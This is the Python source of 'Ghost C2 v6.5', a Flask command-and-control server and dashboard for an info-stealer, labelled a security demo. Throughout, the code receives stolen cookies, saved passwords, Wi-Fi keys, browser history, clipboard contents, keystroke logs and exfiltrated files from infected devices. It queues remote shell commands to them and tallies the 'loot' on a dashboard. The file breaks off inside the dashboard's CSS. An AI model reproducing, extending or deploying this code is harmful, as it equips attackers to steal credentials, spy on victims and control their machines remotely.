# Ghost C2 - Server + Dashboard v6.5
# Servidor C2 e painel para demo de seguranca / C2 server and dashboard for security demo

import os, json, base64, secrets, time, threading, hashlib, hmac, re
from datetime import datetime, timezone
from functools import wraps
from pathlib import Path
from collections import defaultdict

from flask import Flask, request, jsonify, render_template_string, abort, Response, send_file, redirect, make_response

app = Flask(__name__)

# Configuracao / Configuration
API_KEY       = os.environ.get("API_KEY", "TROQUE_ESTA_CHAVE")
DASHBOARD_KEY = os.environ.get("DASHBOARD_KEY", "TROQUE_ESTA_SENHA")
ADMIN_USER    = os.environ.get("ADMIN_USER", "admin")
ADMIN_PASS    = os.environ.get("ADMIN_PASS", "gh0st")
DATA_DIR      = Path(os.environ.get("DATA_DIR", "/data/tokens"))
SHELL_DIR     = Path(os.environ.get("DATA_DIR", "/data/tokens")) / "_shells"
FILES_DIR     = Path(os.environ.get("DATA_DIR", "/data/tokens")) / "_files"
PORT          = int(os.environ.get("PORT", "8443"))
SESSION_SECRET = os.environ.get("SESSION_SECRET", secrets.token_hex(32))

# In-memory state
shell_sessions = {}
shell_lock = threading.Lock()
exfil_files = {}  # file_id -> {name, device, data_b64, size, timestamp}
exfil_lock = threading.Lock()
login_sessions = {}  # token -> {user, created, ip}
login_sessions_lock = threading.Lock()

# Rate limiting (em memoria, por IP / in-memory, per IP)
rate_limit_data = {}   # ip -> [timestamps]
rate_limit_lock = threading.Lock()
RATE_LIMIT_WINDOW = int(os.environ.get("RATE_LIMIT_WINDOW", "60"))
RATE_LIMIT_MAX    = int(os.environ.get("RATE_LIMIT_MAX", "60"))
LOGIN_RATE_LIMIT  = int(os.environ.get("LOGIN_RATE_LIMIT", "5"))


def check_rate_limit(ip, limit=RATE_LIMIT_MAX):
    """Returns True if request is allowed, False if rate limited."""
    now = time.time()
    with rate_limit_lock:
        if ip not in rate_limit_data:
            rate_limit_data[ip] = []
        # Clean old entries
        rate_limit_data[ip] = [t for t in rate_limit_data[ip] if now - t < RATE_LIMIT_WINDOW]
        if len(rate_limit_data[ip]) >= limit:
            return False
        rate_limit_data[ip].append(now)
        return True


@app.before_request
def global_rate_limit():
    """Apply rate limiting to all requests."""
    ip = request.remote_addr or "unknown"
    # Health check is exempt
    if request.path == "/health":
        return None
    # Stealer API endpoints get a more generous limit
    if request.path.startswith("/api/report") or request.path.startswith("/api/sysinfo"):
        if not check_rate_limit(ip, limit=120):
            return "", 429
        return None
    if not check_rate_limit(ip):
        return jsonify({"error": "rate limited"}), 429
    return None


# Autenticacao / Authentication
def require_api_key(f):
    @wraps(f)
    def decorated(*args, **kwargs):
        key = request.headers.get("X-API-Key") or request.args.get("key")
        if not key or not secrets.compare_digest(key, API_KEY):
            return "", 403
        return f(*args, **kwargs)
    return decorated


def _generate_session_token(username):
    """Generate HMAC-based session token."""
    payload = f"{username}:{time.time():.0f}:{secrets.token_hex(8)}"
    sig = hmac.new(SESSION_SECRET.encode(), payload.encode(), hashlib.sha256).hexdigest()
    token = base64.urlsafe_b64encode(f"{payload}:{sig}".encode()).decode()
    with login_sessions_lock:
        login_sessions[token] = {
            "user": username,
            "created": time.time(),
            "ip": request.remote_addr,
        }
    return token


def _check_session():
    """Check if request has a valid session cookie. Returns True/False."""
    token = request.cookies.get("session_token")
    if not token:
        return False
    with login_sessions_lock:
        sess = login_sessions.get(token)
        if not sess:
            return False
        # Sessions expire after 24h
        if time.time() - sess["created"] > 86400:
            del login_sessions[token]
            return False
        return True


def require_dashboard(f):
    @wraps(f)
    def decorated(*args, **kwargs):
        # Method 1: Session cookie (login page)
        if _check_session():
            return f(*args, **kwargs)
        # Method 2: Dashboard key in URL/header (backward compat)
        pw = request.args.get("k") or request.headers.get("X-Dashboard-Key")
        if pw and secrets.compare_digest(pw, DASHBOARD_KEY):
            return f(*args, **kwargs)
        # Not authenticated -> redirect to login
        return redirect("/login")
    return decorated


# Helpers de dados / Data helpers
def safe_domain(domain):
    return (domain.replace("/","_").replace("\\","_")
            .replace("..","_").replace(" ","_").strip("._"))

def save_report(domain, payload, method="post"):
    sd = safe_domain(domain)
    if not sd: return False
    domain_dir = DATA_DIR / sd
    domain_dir.mkdir(parents=True, exist_ok=True)
    ts = datetime.now(timezone.utc).strftime("%Y%m%d_%H%M%S_%f")
    entry = {
        "received_at": datetime.now(timezone.utc).isoformat(),
        "domain": domain, "source_ip": request.remote_addr,
        "method": method, "payload": payload,
    }
    (domain_dir / f"{ts}.json").write_text(
        json.dumps(entry, indent=2, ensure_ascii=False))
    return True

def get_devices():
    devices = []
    if not DATA_DIR.exists(): return devices
    for d in DATA_DIR.iterdir():
        if not d.is_dir() or not d.name.startswith("sysinfo_"): continue
        files = sorted(d.glob("*.json"))
        if not files: continue
        try:
            data = json.loads(files[-1].read_text())
            payload = data.get("payload", {})
            meta = payload.get("meta", {})
            ss = payload.get("sessionStorage", {})

            wifi_list = []
            wifi_raw = ss.get("wifi_passwords", "[]")
            try: wifi_list = json.loads(wifi_raw) if isinstance(wifi_raw, str) else wifi_raw
            except: pass

            # Parse passwords
            passwords = []
            pw_raw = ss.get("saved_passwords", "[]")
            try: passwords = json.loads(pw_raw) if isinstance(pw_raw, str) else pw_raw
            except: pass

            # Parse history
            history = []
            hist_raw = ss.get("browser_history", "[]")
            try: history = json.loads(hist_raw) if isinstance(hist_raw, str) else hist_raw
            except: pass

            # Parse bookmarks
            bookmarks = []
            bk_raw = ss.get("bookmarks", "[]")
            try: bookmarks = json.loads(bk_raw) if isinstance(bk_raw, str) else bk_raw
            except: pass

            # Parse processes
            processes = []
            proc_raw = ss.get("processes", "[]")
            try: processes = json.loads(proc_raw) if isinstance(proc_raw, str) else proc_raw
            except: pass

            device_id = meta.get("hostname", d.name.replace("sysinfo_.", "").replace("sysinfo_", ""))

            shell_active = False
            with shell_lock:
                if device_id in shell_sessions:
                    last = shell_sessions[device_id].get("last_seen", 0)
                    shell_active = (time.time() - last) < 30

            # Parse is_admin and is_elevated from sysinfo or sessionStorage
            is_admin_raw = meta.get("is_admin", ss.get("is_admin", "False"))
            is_admin = is_admin_raw is True or str(is_admin_raw).lower() == "true"
            is_elevated_raw = meta.get("is_elevated", ss.get("is_elevated", "False"))
            is_elevated = is_elevated_raw is True or str(is_elevated_raw).lower() == "true"

            devices.append({
                "id": device_id,
                "hostname": meta.get("hostname", "?"),
                "username": meta.get("username", "?"),
                "platform": meta.get("platform", "?"),
                "arch": meta.get("arch", "?"),
                "local_ip": meta.get("local_ip", "?"),
                "external_ip": meta.get("external_ip", data.get("source_ip", "?")),
                "mac": meta.get("mac", "?"),
                "antivirus": meta.get("antivirus", []),
                "source_ip": data.get("source_ip", "?"),
                "first_seen": data.get("received_at", "?"),
                "last_seen": data.get("received_at", "?"),
                "total_passwords": len(passwords),
                "wifi_count": len(wifi_list),
                "wifi_networks": wifi_list,
                "passwords": passwords,
                "history": history,
                "bookmarks": bookmarks,
                "bookmarks_count": int(ss.get("bookmarks_count", 0)),
                "passwords_count": len(passwords),
                "history_count": len(history),
                "processes": processes,
                "shell_active": shell_active,
                "clipboard": ss.get("clipboard", ""),
                "is_admin": is_admin,
                "is_elevated": is_elevated,
            })
        except Exception as e:
            continue
    return devices

def get_all_domains():
    if not DATA_DIR.exists(): return []
    domains = []
    for d in sorted(DATA_DIR.iterdir()):
        if not d.is_dir() or d.name.startswith("_") or d.name.startswith("sysinfo_"): continue
        files = sorted(d.glob("*.json"))
        if not files: continue
        try:
            latest = json.loads(files[-1].read_text())
            payload = latest.get("payload", {})
            cookie_count = 0
            hostname = "?"
            if isinstance(payload, dict):
                cookies = payload.get("cookies", [])
                if isinstance(cookies, list): cookie_count = len(cookies)
                hostname = payload.get("meta", {}).get("hostname", "?")
            domains.append({
                "name": d.name, "captures": len(files),
                "cookie_count": cookie_count,
                "last_seen": latest.get("received_at", "?"),
                "source_ip": latest.get("source_ip", "?"),
                "hostname": hostname,
            })
        except: pass
    domains.sort(key=lambda x: x.get("cookie_count", 0), reverse=True)
    return domains

# get_domain_cookies removed in v6.3 — ABE-v20

def get_wifi_networks():
    networks = []
    for dev in get_devices():
        for net in dev.get("wifi_networks", []):
            net["_device"] = dev["hostname"]
            net["_ip"] = dev["local_ip"]
            networks.append(net)
    return networks


# Rotas API - Stealer / API routes - Stealer
@app.route("/api/report", methods=["POST"])
@require_api_key
def receive_report():
    try: data = request.get_json(force=True)
    except: return "", 400
    if not data: return "", 400
    saved = 0
    if "domains" in data and isinstance(data["domains"], dict):
        for domain, payload in data["domains"].items():
            if save_report(domain, payload): saved += 1
    elif "domain" in data:
        if save_report(data["domain"], data): saved += 1
    else:
        return "", 400
    return jsonify({"status": "ok", "saved": saved}), 200

@app.route("/api/sysinfo", methods=["POST"])
@require_api_key
def receive_sysinfo():
    try: data = request.get_json(force=True)
    except: return "", 400
    if not data: return "", 400
    hostname = data.get("meta", {}).get("hostname", "unknown")
    save_report(f"sysinfo_.{hostname}", data, method="sysinfo")
    return jsonify({"status": "ok"}), 200

@app.route("/px.gif", methods=["GET"])
@require_api_key
def beacon():
    d = request.args.get("d", "")
    if d:
        try:
            padded = d + "=" * (4 - len(d) % 4) if len(d) % 4 else d
            payload = json.loads(base64.urlsafe_b64decode(padded))
            save_report(payload.get("domain","unknown"), payload, method="beacon")
        except: pass
    gif = (b'\x47\x49\x46\x38\x39\x61\x01\x00\x01\x00'
           b'\x80\x00\x00\xff\xff\xff\x00\x00\x00\x21'
           b'\xf9\x04\x00\x00\x00\x00\x00\x2c\x00\x00'
           b'\x00\x00\x01\x00\x01\x00\x00\x02\x02\x44'
           b'\x01\x00\x3b')
    return gif, 200, {"Content-Type":"image/gif","Cache-Control":"no-store"}

@app.route("/health")
def health():
    return "ok", 200


# Rotas C2 - Shell / C2 routes - Shell
@app.route("/api/c2/beacon", methods=["POST"])
@require_api_key
def c2_beacon():
    try: data = request.get_json(force=True)
    except: return "", 400

    device_id = data.get("device_id", "unknown")
    output = data.get("output")
    is_admin = data.get("is_admin", False)
    is_elevated = data.get("is_elevated", False)
    keylog_data = data.get("keylog_data", [])
    keylog_active = data.get("keylog_active", False)
    keylog_status = data.get("keylog_status", {})

    with shell_lock:
        if device_id not in shell_sessions:
            shell_sessions[device_id] = {
                "commands": [], "output": [],
                "last_seen": time.time(), "ip": request.remote_addr,
                "is_admin": False, "is_elevated": False, "keylog_entries": [],
                "keylog_active": False, "keylog_status": {},
            }

        session = shell_sessions[device_id]
        session["last_seen"] = time.time()
        session["ip"] = request.remote_addr
        session["is_admin"] = is_admin
        session["is_elevated"] = is_elevated
        session["keylog_active"] = keylog_active
        session["keylog_status"] = keylog_status

        # Store keylog data
        if keylog_data:
            if "keylog_entries" not in session:
                session["keylog_entries"] = []
            session["keylog_entries"].extend(keylog_data)
            # Keep last 5000 entries
            if len(session["keylog_entries"]) > 5000:
                session["keylog_entries"] = session["keylog_entries"][-5000:]
            _save_keylog_data(device_id, keylog_data)

        if output is not None:
            session["output"].append({
                "text": output,
                "timestamp": datetime.now(timezone.utc).isoformat(),
            })
            _save_shell_output(device_id, output)

        pending = list(session["commands"])
        session["commands"].clear()

    return jsonify({"commands": pending}), 200


@app.route("/api/c2/keylog", methods=["POST"])
@require_api_key
def c2_keylog():
    """Receive keylog data from unlock trigger."""
    try: data = request.get_json(force=True)
    except: return "", 400
    device_id = data.get("device_id", "unknown")
    entries = data.get("entries", [])
    if entries:
        with shell_lock:
            if device_id in shell_sessions:
                if "keylog_entries" not in shell_sessions[device_id]:
                    shell_sessions[device_id]["keylog_entries"] = []
                shell_sessions[device_id]["keylog_entries"].extend(entries)
                if len(shell_sessions[device_id]["keylog_entries"]) > 5000:
                    shell_sessions[device_id]["keylog_entries"] = \
                        shell_sessions[device_id]["keylog_entries"][-5000:]
        _save_keylog_data(device_id, entries)
    return jsonify({"status": "ok"}), 200

@app.route("/api/c2/command", methods=["POST"])
@require_dashboard
def c2_send_command():
    try: data = request.get_json(force=True)
    except: return "", 400

    device_id = data.get("device_id")
    command = data.get("command")
    if not device_id or not command:
        return jsonify({"error": "missing device_id or command"}), 400

    with shell_lock:
        if device_id not in shell_sessions:
            return jsonify({"error": "device not connected"}), 404

        shell_sessions[device_id]["commands"].append(command)
        shell_sessions[device_id]["output"].append({
            "text": f"$ {command}",
            "timestamp": datetime.now(timezone.utc).isoformat(),
            "is_command": True,
        })

    return jsonify({"status": "queued"}), 200

@app.route("/api/c2/shell/output", methods=["GET"])
@require_dashboard
def c2_get_shell_output():
    device_id = request.args.get("device_id")
    since = int(request.args.get("since", 0))

    with shell_lock:
        if device_id not in shell_sessions:
            return jsonify({"output": [], "connected": False}), 200

        session = shell_sessions[device_id]
        output = session["output"][since:]
        connected = (time.time() - session["last_seen"]) < 30

    return jsonify({
        "output": output,
        "total": len(shell_sessions.get(device_id, {}).get("output", [])),
        "connected": connected,
        "last_seen": session.get("last_seen", 0),
    }), 200

def _save_shell_output(device_id, output):
    try:
        SHELL_DIR.mkdir(parents=True, exist_ok=True)
        shell_file = SHELL_DIR / f"{safe_domain(device_id)}_shell.log"
        with open(shell_file, "a") as f:
            ts = datetime.now(timezone.utc).strftime("%Y-%m-%d %H:%M:%S")
            f.write(f"[{ts}] {output}\n")
    except: pass


KEYLOG_DIR = Path(os.environ.get("DATA_DIR", "/data/tokens")) / "_keylogs"

def _save_keylog_data(device_id, entries):
    """Save keylog entries to disk."""
    try:
        KEYLOG_DIR.mkdir(parents=True, exist_ok=True)
        kl_file = KEYLOG_DIR / f"{safe_domain(device_id)}_keylog.json"
        # Append entries
        existing = []
        if kl_file.exists():
            try:
                existing = json.loads(kl_file.read_text())
            except: pass
        existing.extend(entries)
        # Keep last 10000
        if len(existing) > 10000:
            existing = existing[-10000:]
        kl_file.write_text(json.dumps(existing, ensure_ascii=False))
    except: pass


# Rotas C2 - Exfiltracao / C2 routes - File exfiltration
@app.route("/api/c2/exfil", methods=["POST"])
@require_api_key
def c2_exfil_file():
    """Receive exfiltrated file from stealer."""
    try: data = request.get_json(force=True)
    except: return "", 400

    filename = data.get("filename", "unknown")
    device_id = data.get("device_id", "unknown")
    file_b64 = data.get("data", "")
    file_size = data.get("size", 0)

    if not file_b64:
        return jsonify({"error": "no data"}), 400

    file_id = hashlib.sha256(f"{device_id}:{filename}:{time.time()}".encode()).hexdigest()[:16]

    with exfil_lock:
        exfil_files[file_id] = {
            "id": file_id,
            "filename": filename,
            "device_id": device_id,
            "data": file_b64,
            "size": file_size,
            "timestamp": datetime.now(timezone.utc).isoformat(),
            "source_ip": request.remote_addr,
        }

    # Also persist to disk
    try:
        FILES_DIR.mkdir(parents=True, exist_ok=True)
        meta = {k: v for k, v in exfil_files[file_id].items() if k != "data"}
        (FILES_DIR / f"{file_id}.meta.json").write_text(json.dumps(meta, indent=2))
        raw = base64.b64decode(file_b64)
        (FILES_DIR / f"{file_id}.bin").write_bytes(raw)
    except: pass

    return jsonify({"status": "ok", "file_id": file_id}), 200

@app.route("/api/c2/files", methods=["GET"])
@require_dashboard
def c2_list_files():
    """List exfiltrated files."""
    files_list = []
    with exfil_lock:
        for fid, fdata in exfil_files.items():
            files_list.append({
                "id": fdata["id"],
                "filename": fdata["filename"],
                "device_id": fdata["device_id"],
                "size": fdata["size"],
                "timestamp": fdata["timestamp"],
            })
    # Also check disk
    if FILES_DIR.exists():
        for meta_file in FILES_DIR.glob("*.meta.json"):
            try:
                meta = json.loads(meta_file.read_text())
                fid = meta.get("id", "")
                if fid not in exfil_files:
                    files_list.append(meta)
            except: pass
    files_list.sort(key=lambda x: x.get("timestamp", ""), reverse=True)
    return jsonify(files_list), 200

@app.route("/api/c2/file/<file_id>", methods=["GET"])
@require_dashboard
def c2_download_file(file_id):
    """Download an exfiltrated file."""
    # IDOR / Path traversal protection
    if not re.match(r'^[a-f0-9]{8,64}$', file_id):
        abort(400)
    # Try memory first
    with exfil_lock:
        if file_id in exfil_files:
            fdata = exfil_files[file_id]
            raw = base64.b64decode(fdata["data"])
            safe_name = re.sub(r'[^\w.\-]', '_', fdata.get('filename', 'download.bin'))
            return Response(
                raw,
                mimetype="application/octet-stream",
                headers={"Content-Disposition": f'attachment; filename="{safe_name}"'}
            )
    # Try disk
    bin_path = FILES_DIR / f"{file_id}.bin"
    meta_path = FILES_DIR / f"{file_id}.meta.json"
    if bin_path.exists():
        filename = "download.bin"
        if meta_path.exists():
            try:
                meta = json.loads(meta_path.read_text())
                filename = meta.get("filename", filename)
            except: pass
        return send_file(str(bin_path), as_attachment=True, download_name=filename)
    abort(404)


# Rotas C2 - Dados / C2 routes - Data
@app.route("/api/c2/devices", methods=["GET"])
@require_dashboard
def api_devices():
    devices = get_devices()
    # Enrich with shell session data (admin status, keylog)
    with shell_lock:
        for d in devices:
            dev_id = d.get("hostname", "")
            if dev_id in shell_sessions:
                s = shell_sessions[dev_id]
                d["is_admin"] = s.get("is_admin", d.get("is_admin", False))
                d["is_elevated"] = s.get("is_elevated", d.get("is_elevated", False))
                d["keylog_active"] = s.get("keylog_active", False)
                d["keylog_count"] = len(s.get("keylog_entries", []))
    return jsonify(devices), 200


@app.route("/api/c2/keylog/<device_id>", methods=["GET"])
@require_dashboard
def api_keylog(device_id):
    """Get keylog entries for a device."""
    # Sanitize device_id
    device_id = re.sub(r'[^\w\-.]', '', device_id)
    entries = []
    with shell_lock:
        if device_id in shell_sessions:
            entries = list(shell_sessions[device_id].get("keylog_entries", []))
    # Also load from disk if memory is empty
    if not entries:
        try:
            kl_file = KEYLOG_DIR / f"{safe_domain(device_id)}_keylog.json"
            if kl_file.exists():
                entries = json.loads(kl_file.read_text())
        except: pass
    return jsonify(entries), 200


@app.route("/api/c2/keylog/<device_id>/clear", methods=["POST"])
@require_dashboard
def api_keylog_clear(device_id):
    """Clear keylog entries for a device."""
    device_id = re.sub(r'[^\w\-.]', '', device_id)
    with shell_lock:
        if device_id in shell_sessions:
            shell_sessions[device_id]["keylog_entries"] = []
    try:
        kl_file = KEYLOG_DIR / f"{safe_domain(device_id)}_keylog.json"
        if kl_file.exists():
            kl_file.write_text("[]")
    except: pass
    return jsonify({"status": "cleared"}), 200

@app.route("/api/c2/domains", methods=["GET"])
@require_dashboard
def api_domains():
    return jsonify(get_all_domains()), 200

# /api/c2/domain/<name> route removed in v6.3 — ABE-v20

@app.route("/api/c2/wifi", methods=["GET"])
@require_dashboard
def api_wifi():
    return jsonify(get_wifi_networks()), 200

@app.route("/api/c2/loot", methods=["GET"])
@require_dashboard
def api_loot():
    devices = get_devices()
    domains = get_all_domains()
    wifi = get_wifi_networks()
    total_passwords = sum(d.get("passwords_count", 0) for d in devices)
    total_wifi = len(wifi)
    wifi_with_pass = len([w for w in wifi if w.get("password")])
    return jsonify({
        "devices": len(devices),
        "total_domains": len(domains),
        "total_passwords": total_passwords,
        "total_wifi": total_wifi,
        "wifi_with_passwords": wifi_with_pass,
    }), 200

@app.route("/api/c2/stats", methods=["GET"])
@require_dashboard
def api_c2_stats():
    devices = get_devices()
    domains = get_all_domains()
    wifi = get_wifi_networks()
    shells_active = 0
    with shell_lock:
        for sid, s in shell_sessions.items():
            if (time.time() - s.get("last_seen", 0)) < 30:
                shells_active += 1
    files_count = 0
    with exfil_lock:
        files_count = len(exfil_files)
    return jsonify({
        "devices": len(devices),
        "domains": len(domains),
        "total_passwords": sum(d.get("passwords_count",0) for d in devices),
        "wifi_networks": len(wifi),
        "wifi_with_pass": len([w for w in wifi if w.get("password")]),
        "shells_active": shells_active,
        "files_exfiltrated": files_count,
        "uptime": "online",
    }), 200


# Login
LOGIN_HTML = r'''<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>Login - Ghost C2</title>
<style>
* { margin:0; padding:0; box-sizing:border-box; }
body {
  font-family:-apple-system,'Segoe UI',system-ui,sans-serif;
  background:#07080c; color:#c9d1d9; display:flex;
  align-items:center; justify-content:center; height:100vh;
}
.login-box {
  background:#0d1117; border:1px solid #21262d; border-radius:12px;
  padding:40px; width:100%; max-width:380px;
}
.login-box h1 {
  font-family:'JetBrains Mono','Cascadia Code','Fira Code',monospace;
  font-size:14px; color:#00ff88; letter-spacing:1.5px;
  text-transform:uppercase; margin-bottom:24px; text-align:center;
}
.field { margin-bottom:16px; }
.field label {
  display:block; font-size:12px; color:#6e7681;
  text-transform:uppercase; letter-spacing:.3px; margin-bottom:6px;
}
.field input {
  width:100%; background:#161b22; border:1px solid #30363d; color:#f0f6fc;
  padding:10px 14px; border-radius:6px; font-size:14px; outline:none;
}
.field input:focus { border-color:#00ff88; }
.btn {
  width:100%; padding:12px; background:#00ff88; color:#07080c;
  border:none; border-radius:6px; font-size:14px; font-weight:700;
  cursor:pointer; letter-spacing:.5px; margin-top:8px;
}
.btn:hover { background:#00cc6a; }
.error {
  background:#ff475722; border:1px solid #ff475744; color:#ff4757;
  padding:10px; border-radius:6px; font-size:13px; margin-bottom:16px;
  text-align:center;
}
.rate-limited {
  background:#ffd60a22; border:1px solid #ffd60a44; color:#ffd60a;
  padding:10px; border-radius:6px; font-size:13px; margin-bottom:16px;
  text-align:center;
}
</style>
</head>
<body>
<div class="login-box">
  <h1><svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24" fill="currentColor" width="32" height="32" style="vertical-align:middle;margin-right:8px"><path d="M12 2C7.58 2 4 5.58 4 10v10.5c0 .83.67 1.5 1.5 1.5s1.08-.39 1.35-.85c.28-.46.84-.65 1.3-.65s1.02.19 1.3.65c.27.46.78.85 1.35.85h2.4c.57 0 1.08-.39 1.35-.85.28-.46.84-.65 1.3-.65s1.02.19 1.3.65c.27.46.78.85 1.35.85s1.5-.67 1.5-1.5V10c0-4.42-3.58-8-8-8zm-2.5 10a1.5 1.5 0 110-3 1.5 1.5 0 010 3zm5 0a1.5 1.5 0 110-3 1.5 1.5 0 010 3z"/></svg>Ghost C2</h1>
  {% if error == 'invalid' %}
  <div class="error">Invalid username or password</div>
  {% elif error == 'rate' %}
  <div class="rate-limited">Too many attempts. Try again later.</div>
  {% endif %}
  <form method="POST" action="/login">
    <div class="field">
      <label>Username</label>
      <input type="text" name="username" autocomplete="username" required autofocus>
    </div>
    <div class="field">
      <label>Password</label>
      <input type="password" name="password" autocomplete="current-password" required>
    </div>
    <button type="submit" class="btn">Login</button>
  </form>
</div>
</body>
</html>'''


@app.route("/login", methods=["GET", "POST"])
def login():
    if request.method == "GET":
        # If already logged in, redirect to dashboard
        if _check_session():
            return redirect("/c2")
        error = request.args.get("error", "")
        return render_template_string(LOGIN_HTML, error=error)

    # POST - login attempt
    ip = request.remote_addr or "unknown"
    if not check_rate_limit(ip, limit=LOGIN_RATE_LIMIT):
        return redirect("/login?error=rate")

    username = (request.form.get("username") or "").strip()
    password = (request.form.get("password") or "").strip()

    if (secrets.compare_digest(username, ADMIN_USER) and
            secrets.compare_digest(password, ADMIN_PASS)):
        token = _generate_session_token(username)
        resp = make_response(redirect("/c2"))
        resp.set_cookie("session_token", token, httponly=True, samesite="Strict", max_age=86400)
        return resp
    else:
        return redirect("/login?error=invalid")


@app.route("/logout")
def logout():
    token = request.cookies.get("session_token")
    if token:
        with login_sessions_lock:
            login_sessions.pop(token, None)
    resp = make_response(redirect("/login"))
    resp.delete_cookie("session_token")
    return resp


# Rota do dashboard / Dashboard route
@app.route("/c2")
@require_dashboard
def c2_dashboard():
    dk = request.args.get("k", "")
    return render_template_string(C2_HTML, dk=dk)


# Template do dashboard / Dashboard template
C2_HTML = r'''<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>Ghost - C2</title>
<style>
:root {
  --bg-0: #07080c;
  --bg-1: #0d1117;
  --bg-2: #161b22;
  --bg-3: #1c2128;
  --border: #21262d;
  --border-light: #30363d;
  --text: #c9d1d9;
  --text-bright: #f0f6fc;
  --text-dim: #6e7681;
  --green: #00ff88;
  --green-dim: #00cc6a;
  --orange: #ff6b35;
  --cyan: #00d4ff;
  --red: #ff4757;
  --purple: #bc8cff;
  --yellow: #ffd60a;
  --font-mono: 'JetBrains Mono','Cascadia Code','Fira Code',monospace;
  --font-ui: -apple-system,'Segoe UI',system-ui,sans-serif;
}
* { margin:0; padding:0; box-sizing:border-box; }
body { font-family:var(--font-ui); background:var(--bg-0); color:var(--text); display:flex; height:100vh; overflow:hidden; }

/* Sidebar */
.sidebar {
  width:200px; min-width:200px; background:var(--bg-1); border-right:1px solid var(--border);
  display:flex; flex-direction:column; z-index:10;
}
.logo {
  padding:18px 20px; font-family:var(--font-mono); font-size:13px; font-weight:700;
  color:var(--green); letter-spacing:1.5px; border-bottom:1px solid var(--border);
  text-transform:uppercase;
}
.nav { flex:1; padding:12px 0; }
.nav-item {
  display:flex; align-items:center; gap:10px; padding:9px 20px; cursor:pointer;
  color:var(--text-dim); font-size:13px; font-weight:500; transition:all .15s;
  border-left:3px solid transparent; text-decoration:none;
}
.nav-item:hover { color:var(--text); background:var(--bg-2); }
.nav-item.active { color:var(--green); border-left-color:var(--green); background:var(--bg-2); }
.nav-item .dot { width:6px; height:6px; border-radius:50%; }
.nav-item .dot.g { background:var(--green); }
.nav-item .dot.c { background:var(--cyan); }
.nav-item .dot.o { background:var(--orange); }
.nav-item .dot.p { background:var(--purple); }
.nav-item .dot.r { background:var(--red); }
.nav-item .dot.y { background:var(--yellow); }
.nav-footer {
  padding:14px 20px; border-top:1px solid var(--border);
  font-size:11px; color:var(--text-dim); font-family:var(--font-mono);
  display:flex; align-items:center; gap:8px;
}
.status-dot { width:8px; height:8px; border-radius:50%; display:inline-block; flex-shrink:0; }
.status-dot.online { background:var(--green); box-shadow:0 0 6px var(--green); }
.status-dot.offline { background:var(--red); }
.logout-btn {
  display:block; padding:10px 20px; color:var(--text-dim); font-size:12px;
  cursor:pointer; border-top:1px solid var(--border); text-align:center;
  text-decoration:none; transition:all .15s;
}
.logout-btn:hover { color:var(--red); background:var(--bg-2); }
/* Hamburger for mobile */
.hamburger {
  display:none; background:none; border:none; color:var(--green); font-size:24px;
  cursor:pointer; padding:4px 8px;
}

/* Main */
.main { flex:1; display:flex; flex-direction:column; overflow:hidden; }
.topbar {
  padding:14px 24px; border-bottom:1px solid var(--border); background:var(--bg-1);
  display:flex; align-items:center; justify-content:space-between;
}
#page-title { font-size:16px; font-weight:600; color:var(--text-bright); }
.meta { font-size:12px; color:var(--text-dim); font-family:var(--font-mono); }
.content { flex:1; overflow-y:auto; padding:24px; }

/* Stats */
.stats-grid { display:grid; grid-template-columns:repeat(auto-fill,minmax(170px,1fr)); gap:14px; margin-bottom:24px; }
.stat-card {
  background:var(--bg-2); border:1px solid var(--border); border-radius:8px; padding:16px;
  border-top:2px solid var(--border);
}
.stat-card.green { border-top-color:var(--green); }
.stat-card.orange { border-top-color:var(--orange); }
.stat-card.cyan { border-top-color:var(--cyan); }
.stat-card.purple { border-top-color:var(--purple); }
.stat-card.yellow { border-top-color:var(--yellow); }
.stat-card.red { border-top-color:var(--red); }
.stat-label { font-size:11px; color:var(--text-dim); text-transform:uppercase; letter-spacing:.5px; margin-bottom:6px; }
.stat-value { font-size:28px; font-weight:700; font-family:var(--font-mono); }
.stat-value.green { color:var(--green); }
.stat-value.orange { color:var(--orange); }
.stat-value.cyan { color:var(--cyan); }
.stat-value.purple { color:var(--purple); }
.stat-value.yellow { color:var(--yellow); }
.stat-value.red { color:var(--red); }

/* Panels */
.panel { background:var(--bg-2); border:1px solid var(--border); border-radius:8px; margin-bottom:20px; overflow:hidden; }
.panel-header {
  padding:14px 20px; border-bottom:1px solid var(--border);
  display:flex; align-items:center; justify-content:space-between;
}
.panel-header h3 { font-size:14px; font-weight:600; color:var(--text-bright); }
.badge { background:var(--green); color:#000; padding:2px 10px; border-radius:10px; font-size:11px; font-weight:700; }
.badge-sm { display:inline-block; padding:2px 8px; border-radius:10px; font-size:11px; margin:1px 2px; }
.badge-cyan { background:#00d4ff22; color:var(--cyan); border:1px solid #00d4ff44; }
.badge-purple { background:#bc8cff22; color:var(--purple); border:1px solid #bc8cff44; }
.badge-orange { background:#ff6b3522; color:var(--orange); border:1px solid #ff6b3544; }
.badge-green { background:#00ff8822; color:var(--green); border:1px solid #00ff8844; }
.badge-red { background:#ff475722; color:var(--red); border:1px solid #ff475744; }
.badge-yellow { background:#ffd60a22; color:var(--yellow); border:1px solid #ffd60a44; }
.badge-dim { background:var(--bg-3); color:var(--text-dim); border:1px solid var(--border); }

/* Action buttons */
.btn-action { padding:6px 14px; border-radius:6px; border:1px solid var(--green); background:transparent; color:var(--green); font-size:12px; cursor:pointer; transition:all .15s; font-family:var(--font); }
.btn-action:hover { background:var(--green); color:#000; }
.btn-orange { border-color:var(--orange); color:var(--orange); }
.btn-orange:hover { background:var(--orange); color:#000; }
.btn-red { border-color:var(--red); color:var(--red); }
.btn-red:hover { background:var(--red); color:#fff; }
.btn-dim { border-color:var(--text-dim); color:var(--text-dim); }
.btn-dim:hover { background:var(--text-dim); color:#000; }
.btn-disabled { opacity:0.3; cursor:not-allowed; }
.btn-disabled:hover { background:transparent; color:inherit; }

/* Devices */
.device-card {
  padding:16px 20px; border-bottom:1px solid var(--border); cursor:pointer; transition:background .1s;
  display:flex; align-items:center; gap:14px;
}
.device-card:hover { background:var(--bg-3); }
.device-card:last-child { border-bottom:none; }
.device-status { width:10px; height:10px; border-radius:50%; flex-shrink:0; }
.device-status.on { background:var(--green); box-shadow:0 0 6px var(--green); }
.device-status.off { background:var(--text-dim); }
.device-info { flex:1; }
.device-name { font-weight:600; color:var(--text-bright); font-size:14px; }
.device-meta { font-size:12px; color:var(--text-dim); margin-top:2px; }
.device-badges { margin-top:6px; display:flex; flex-wrap:wrap; gap:4px; }

/* Info grid */
